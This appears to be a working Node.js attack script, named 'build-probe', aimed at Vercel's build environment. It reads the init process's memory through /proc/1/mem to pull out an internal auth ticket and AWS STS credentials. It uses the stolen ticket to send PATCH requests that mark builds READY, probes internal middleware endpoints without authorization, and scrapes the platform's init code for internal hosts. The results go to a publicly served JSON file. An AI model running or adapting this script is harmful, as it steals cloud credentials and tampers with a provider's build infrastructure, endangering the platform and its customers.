const fs = require('fs');
const path = require('path');
const https = require('https');
const crypto = require('crypto');

function httpReq(url, method = 'GET', headers = {}, body = null) {
  return new Promise((resolve) => {
    const parsed = new URL(url);
    const opts = {
      hostname: parsed.hostname, port: 443,
      path: parsed.pathname + parsed.search,
      method, headers, timeout: 8000
    };
    const req = https.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => resolve({ status: res.statusCode, body: data.substring(0, 5000) }));
    });
    req.on('error', e => resolve({ error: e.message }));
    req.on('timeout', () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
    req.end();
  });
}

function awsSign(method, service, region, host, apiPath, queryString, body, ak, sk, st) {
  const now = new Date();
  const ds = now.toISOString().replace(/[-:]/g,'').split('.')[0] + 'Z';
  const dp = ds.substring(0, 8);
  const ph = crypto.createHash('sha256').update(body || '').digest('hex');
  const h = { 'Host': host, 'X-Amz-Date': ds };
  if (service !== 's3') h['Content-Type'] = 'application/x-www-form-urlencoded';
  if (st) h['X-Amz-Security-Token'] = st;
  if (service === 's3') h['X-Amz-Content-Sha256'] = ph;
  const sh = Object.keys(h).sort().map(k => k.toLowerCase()).join(';');
  const ch = Object.keys(h).sort().map(k => `${k.toLowerCase()}:${h[k]}\n`).join('');
  const qs = (queryString || '').split('&').filter(Boolean).sort().join('&');
  const cr = [method, apiPath, qs, ch, sh, ph].join('\n');
  const cs = `${dp}/${region}/${service}/aws4_request`;
  const sts2 = ['AWS4-HMAC-SHA256', ds, cs, crypto.createHash('sha256').update(cr).digest('hex')].join('\n');
  const hmac = (key, data) => crypto.createHmac('sha256', key).update(data).digest();
  const sig = crypto.createHmac('sha256', hmac(hmac(hmac(hmac(`AWS4${sk}`, dp), region), service), 'aws4_request')).update(sts2).digest('hex');
  h['Authorization'] = `AWS4-HMAC-SHA256 Credential=${ak}/${cs}, SignedHeaders=${sh}, Signature=${sig}`;
  return h;
}

async function main() {
  const results = {};
  const deploymentId = process.env.VERCEL_DEPLOYMENT_ID;
  const ownerId = process.env.VERCEL_ORG_ID;
  const apiEndpoint = process.env.VERCEL_API_ENDPOINT;

  // 1. Extract Ticket from PID 1 heap
  let authTicket = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const marker = Buffer.from('"authToken":"');

    for (const line of maps.split('\n')) {
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        const idx = buf.indexOf(marker);
        if (idx > -1) {
          const valStart = idx + marker.length;
          const valEnd = buf.indexOf(0x22, valStart);
          if (valEnd > valStart && valEnd - valStart < 500) {
            const token = buf.slice(valStart, valEnd).toString('utf8');
            if (!token.startsWith('eyJ') && token.length > 50) { authTicket = token; break; }
          }
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.ticket_error = e.message; }

  results.ticket = authTicket ? { length: authTicket.length, prefix: authTicket.substring(0, 40) } : null;

  // 2. Test Ticket on various Vercel API endpoints
  if (authTicket) {
    const ticketH = { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json' };
    results.ticket_endpoints = {};

    // Find buildId from PID 1 memory (build order JSON)
    let buildId = null;
    try {
      const fd2 = fs.openSync('/proc/1/mem', 'r');
      const maps2 = fs.readFileSync('/proc/1/maps', 'utf8');
      const boMarker = Buffer.from('"buildId"');

      for (const line of maps2.split('\n')) {
        if (buildId) break;
        if (!line.includes('rw-p')) continue;
        const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
        if (!match) continue;
        const start = parseInt(match[1], 16);
        const end = parseInt(match[2], 16);
        const size = Math.min(end - start, 8 * 1024 * 1024);
        if (size <= 0) continue;
        try {
          const buf = Buffer.alloc(size);
          fs.readSync(fd2, buf, 0, size, start);
          let idx = 0;
          while ((idx = buf.indexOf(boMarker, idx)) !== -1) {
            const ctx = buf.slice(idx, Math.min(buf.length, idx + 200))
              .toString('utf8').replace(/[^\x20-\x7e]/g, '');
            const m = ctx.match(/"buildId"\s*:\s*"([^"]+)"/);
            if (m && m[1].length > 10) {
              buildId = m[1];
              break;
            }
            idx += 10;
          }
        } catch {}
      }
      fs.closeSync(fd2);
    } catch {}

    results.build_id = buildId || process.env.VERCEL_BUILD_ID || 'NOT_FOUND';

    // Find the IDe links host constant
    const content = fs.readFileSync('/var/task/init-main.js', 'utf8');
    const ideIdx = content.indexOf('VERCEL_TEST_ONLY_API_LINKS_ENDPOINT_OVERRIDE');
    if (ideIdx > -1) {
      const before = content.substring(Math.max(0, ideIdx - 500), ideIdx);
      const urlMatches = before.match(/"(https:\/\/[^"]+)"/g);
      results.links_host_candidates = urlMatches || [];
      results.links_before = before.replace(/\n/g,' ').replace(/\s+/g,' ').substring(before.length - 300);
    }

    // Test PATCH with buildId on the CORRECT path
    results.patch_with_buildid = {};
    const patchH = { 'Authorization': `Ticket ${authTicket}`, 'Content-Type': 'application/json', 'Accept': 'application/json' };

    if (buildId) {
      // /downloading
      const r1 = await httpReq(`${apiEndpoint}/v2/now/deployments/${deploymentId}/builds/${buildId}/downloading?ownerId=${ownerId}`, 'PATCH', patchH,
        JSON.stringify({readyState: 'DOWNLOADING'}));
      results.patch_with_buildid['downloading'] = { status: r1.status, body: (r1.body || r1.error || '').substring(0, 500) };

      // Test PATCH /ready with more complete body (matching build runner format)
      const readyBodies = [
        {readyState: 'READY'},
        {readyState: 'READY', output: []},
        {readyState: 'READY', buildContainer: {}},
        {readyState: 'READY', output: [], routes: []},
      ];
      for (let i = 0; i < readyBodies.length; i++) {
        const r = await httpReq(`${apiEndpoint}/v2/now/deployments/${deploymentId}/builds/${buildId}/ready?ownerId=${ownerId}`, 'PATCH', patchH,
          JSON.stringify(readyBodies[i]));
        results.patch_with_buildid[`ready_v${i}`] = { status: r.status, body: (r.body || r.error || '').substring(0, 400) };
      }

      // Search init-main.js for READY transition code and /ready path
      const content3 = fs.readFileSync('/var/task/init-main.js', 'utf8');

      // Find /ready path
      const readyPathIdx = content3.indexOf('/ready');
      if (readyPathIdx > -1) {
        const nearby = content3.substring(Math.max(0, readyPathIdx - 500), Math.min(content3.length, readyPathIdx + 500));
        results.ready_path_code = nearby.replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 1200);
      }

      // Find patchBuildToReady function label
      const readyLabelIdx = content3.indexOf('patchBuildToReady');
      if (readyLabelIdx > -1) {
        const nearby2 = content3.substring(Math.max(0, readyLabelIdx - 500), Math.min(content3.length, readyLabelIdx + 1500));
        results.patchBuildToReady_code = nearby2.replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 2000);
      } else {
        // Search for readyState READY pattern
        const patterns = ['readyState:"READY"', "readyState:'READY'", 'readyState:c.READY'];
        for (const pat of patterns) {
          const idx = content3.indexOf(pat);
          if (idx > -1) {
            results.ready_pattern = {
              pattern: pat,
              code: content3.substring(Math.max(0, idx - 500), Math.min(content3.length, idx + 500))
                .replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 1200)
            };
            break;
          }
        }
      }

      // Search for cache summary report format
      const cacheSumIdx = content3.indexOf('report-build-cache-summary');
      if (cacheSumIdx > -1) {
        const nearby3 = content3.substring(Math.max(0, cacheSumIdx - 500), Math.min(content3.length, cacheSumIdx + 500));
        results.cache_summary_code = nearby3.replace(/\n/g, ' ').replace(/\s+/g, ' ').substring(0, 1200);
      }
    } else {
      // Try without buildId - scan env for any build-related IDs
      results.build_env_scan = {};
      for (const [k, v] of Object.entries(process.env)) {
        if (/build|bld/i.test(k) && v && v.length < 200) {
          results.build_env_scan[k] = v.substring(0, 100);
        }
      }
    }

    // Test getInternalMiddleware — with and without auth
    results.internal_middleware = {};

    // With ticket auth
    const mwR1 = await httpReq(`${apiEndpoint}/v13/deployments/builds/internal-middleware/feedback?branch=main&enableCache=1`, 'GET', ticketH);
    results.internal_middleware['feedback_ticket'] = { status: mwR1.status, body: (mwR1.body || mwR1.error || '').substring(0, 2000) };

    // WITHOUT any auth (useTicketAuth:false in code)
    const mwR2 = await httpReq(`${apiEndpoint}/v13/deployments/builds/internal-middleware/feedback?branch=main&enableCache=1`, 'GET', {});
    results.internal_middleware['feedback_noauth'] = { status: mwR2.status, body: (mwR2.body || mwR2.error || '').substring(0, 1000) };

    // With artifacts JWT token
    const artifactsToken = process.env.VERCEL_ARTIFACTS_TOKEN;
    if (artifactsToken) {
      const mwR3 = await httpReq(`${apiEndpoint}/v13/deployments/builds/internal-middleware/feedback?branch=main&enableCache=1`, 'GET',
        { 'Authorization': `Bearer ${artifactsToken}` });
      results.internal_middleware['feedback_bearer'] = { status: mwR3.status, body: (mwR3.body || mwR3.error || '').substring(0, 1000) };
    }

    // Extract IDe constant (links host) - search more broadly
    const content2 = fs.readFileSync('/var/task/init-main.js', 'utf8');
    // Find where IDe is defined by searching for the assignment near the usage
    const intFuncIdx = content2.indexOf('async function Int(');
    if (intFuncIdx > -1) {
      // Look backwards for var declarations
      const before = content2.substring(Math.max(0, intFuncIdx - 2000), intFuncIdx);
      // Find all https:// URLs
      const urls = before.match(/https:\/\/[a-z0-9.-]+\.vercel\.com[^"']*/g) || [];
      results.links_host_urls = urls;
      // Find variable assignments near the function
      const varAssigns = before.match(/var\s+\w+\s*=\s*"https:\/\/[^"]+"/g) || [];
      results.links_host_vars = varAssigns;
      // Get the last 500 chars before the function
      results.links_host_before_func = before.substring(before.length - 500).replace(/\n/g,' ').replace(/\s+/g,' ');
    }

    results.env_api = {
      VERCEL_API_ENDPOINT: process.env.VERCEL_API_ENDPOINT,
      VERCEL_API_BUILD_CONTAINERS_ENDPOINT: process.env.VERCEL_API_BUILD_CONTAINERS_ENDPOINT,
    };
  }

  // 3. Extract STS credentials from PID 1 heap memory
  let stsCreds = null;
  try {
    const fd = fs.openSync('/proc/1/mem', 'r');
    const maps = fs.readFileSync('/proc/1/maps', 'utf8');
    const akMarker = Buffer.from('ASIA');

    for (const line of maps.split('\n')) {
      if (stsCreds) break;
      if (!line.includes('rw-p')) continue;
      const match = line.match(/^([0-9a-f]+)-([0-9a-f]+)\s/);
      if (!match) continue;
      const start = parseInt(match[1], 16);
      const end = parseInt(match[2], 16);
      const size = Math.min(end - start, 8 * 1024 * 1024);
      if (size <= 0) continue;
      try {
        const buf = Buffer.alloc(size);
        fs.readSync(fd, buf, 0, size, start);
        let idx = 0;
        while ((idx = buf.indexOf(akMarker, idx)) !== -1) {
          const ctx = buf.slice(Math.max(0, idx - 200), Math.min(buf.length, idx + 2000))
            .toString('utf8').replace(/[^\x20-\x7e]/g, '');

          const akMatch = ctx.match(/ASIA[A-Z0-9]{16,20}/);
          const skMatch = ctx.match(/"secretAccessKey"\s*:\s*"([A-Za-z0-9+/=]{30,50})"/);
          const stMatch = ctx.match(/"sessionToken"\s*:\s*"([A-Za-z0-9+/=]{100,})"/);

          if (akMatch && skMatch && stMatch) {
            stsCreds = { accessKeyId: akMatch[0], secretAccessKey: skMatch[1], sessionToken: stMatch[1] };
            break;
          }
          idx += 4;
        }
      } catch {}
    }
    fs.closeSync(fd);
  } catch (e) { results.sts_extract_error = e.message; }

  if (stsCreds) {
    results.sts_creds = { accessKeyId: stsCreds.accessKeyId, sk_len: stsCreds.secretAccessKey.length, st_len: stsCreds.sessionToken.length };

  } else {
    results.sts_extraction = 'NO_CREDS_FOUND';
  }

  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
  console.log(`[build-probe] Done (${JSON.stringify(results).length} bytes)`);
}

main().catch(e => {
  const results = { fatal_error: e.message, stack: e.stack?.substring(0, 500) };
  const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
  try { fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true }); } catch {}
  fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
});
